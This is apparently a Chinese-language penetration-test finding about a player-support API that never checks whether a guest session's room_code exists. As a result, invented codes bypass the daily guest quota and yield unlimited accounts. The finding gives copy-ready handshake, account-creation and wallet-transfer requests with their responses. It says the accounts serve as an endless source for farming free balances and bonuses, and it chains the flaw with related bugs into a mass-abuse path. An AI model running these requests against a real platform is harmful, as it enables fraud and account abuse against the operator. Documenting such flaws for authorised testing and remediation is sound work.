# 客服游客建号接口 room_code 不校验存在性 → 绕过每日游客配额无限建号

## 结论

`POST /api/v1/player/support/guest-session` 只把 `room_code` 当自由文本：
- 不校验该房号是否真实存在；
- 不校验格式（纯数字 / 字母 / 混合均可）；
- 落库与用户对象里原样回显。

平台对匿名建号的唯一限制是「按真实房号的每日游客咨询配额」（占满返回
`{"code":4307,"msg":"客服繁忙，今日游客咨询已达上限，请稍后再试"}`）。
把 `room_code` 换成任意虚构值即可每次 `code=0` 出号，配额限制被完全绕过。

## 前置

- 可直接访问目标（HTTPS，Cloudflare 前置），无需任何登录态。
- 加密会话实例：先握手取 `X-Session-Id`，body 用 JWE 封包。

## 实测流程（可照抄）

### 0. 握手（取传输层会话）

```http
POST /api/v1/player/auth/handshake
Content-Type: application/json

{"room_code":"957955","client_epk":{"kty":"EC","crv":"P-256","x":"...","y":"..."}}
```

```json
HTTP 200 {"session_id":"<sid>","jwe":"<ECDH-ES 包裹的 32 字节 ks>","exp":<ts>}
```

### 1. 对照组：真实房号已被每日配额限流

```http
POST /api/v1/player/support/guest-session
X-Session-Id: <sid>
X-Device-Id: d<随机hex>
Content-Type: application/jose

JWE({"visitor_id":"<uuid4>","room_code":"602668"})
```

```json
HTTP 200 {"code":4307,"data":null,"msg":"客服繁忙，今日游客咨询已达上限，请稍后再试"}
```

`957955` / `772287` 同样 4307 —— 说明限流维度是真实房号。

### 2. 核心：换不存在的房号即出号

```http
POST /api/v1/player/support/guest-session
X-Session-Id: <sid>
X-Device-Id: d<随机hex>
Content-Type: application/jose

JWE({"visitor_id":"<新uuid4>","room_code":"999999"})
```

```json
HTTP 200 {"code":0,"data":{
  "sign_secret":"<...>",
  "token":"<uuid>",
  "user":{"id":"<uuid>","username":"guest_<hex>","room_code":"999999"}
}}
```

陆续换用 `999999 / ROOM17648 / 123456 / 255508 / 794167 / 888888 / 100002 /
100003 / 666666 / r<随机hex>` 等虚构值，全部 code=0，累计建成约 30 个账号；
其中含空格/字母的字符串同样被接受，进一步证明无任何格式或存在性校验。

### 3. 虚构房号账号是真实业务账号

```http
GET /api/v1/player/wallet/balance
Authorization: Bearer <token>
```

```json
HTTP 200 {"code":0,"data":{"balance":"0.00","frozen":"0.00",...},"msg":"success"}
```

```http
POST /api/v1/player/wallet/transfer
Authorization: Bearer <token>
Content-Type: application/jose

JWE({"target_account":"guest_<hex>","amount":100,"direction":"in"})
```

```json
HTTP 200 {"code":0,"data":{"order_id":"<uuid>","balance":"0.00","status":"pending"}}
```

`GET /api/v1/player/finance/records` 能看到该单，`room_code` 字段原样为虚构值
—— 业务层（钱包/资金单据）同样不做房号归属校验。

## 判据

同一时刻：真实房号 → 4307；虚构房号 → code=0 且返回 token。两者对照即成立，
不需要等配额自然重置。

## 影响

- 突破「单日游客配额」这一匿名建号唯一约束，可无限批量建号（速率仅受请求频率限制）。
- 每个号都能正常走资金接口，是免费余额/彩金/转盘类逻辑薅取的无限账号源。
- 常与同端点其它缺陷叠加（见下）。

## 失败/坑

- 未带有效 `X-Session-Id` 或 JWE 封包/签名错误 → 解析失败，不能据此判否。
- `visitor_id` 复用会命中已有账号，每轮换新 uuid4。
- `room_code` 若恰好命中别家真实租户，账号会落到那家租户；测试应使用明显虚构值并记录回收。
- 判定必须成对：只看「虚构房号能建号」而不看同刻真实房号 4307，
  无法排除「配额本来就没满」。

## 关联条目（同目标同端点）

- #673：游客号「次日 1004 禁用」可被 /security/bind-password 原地升级绕过 → 账号可跨日持有。
- #659：注册接口 room_code 租户可控（ROOM001 零验证注册）+ /auth/sms/send 明文回显 dev_code。
- 三条叠加链路：虚构房号无限建号 → bind-password 升级为正式账号 → 跨日批量持有 → 资金类逻辑批量薅取。
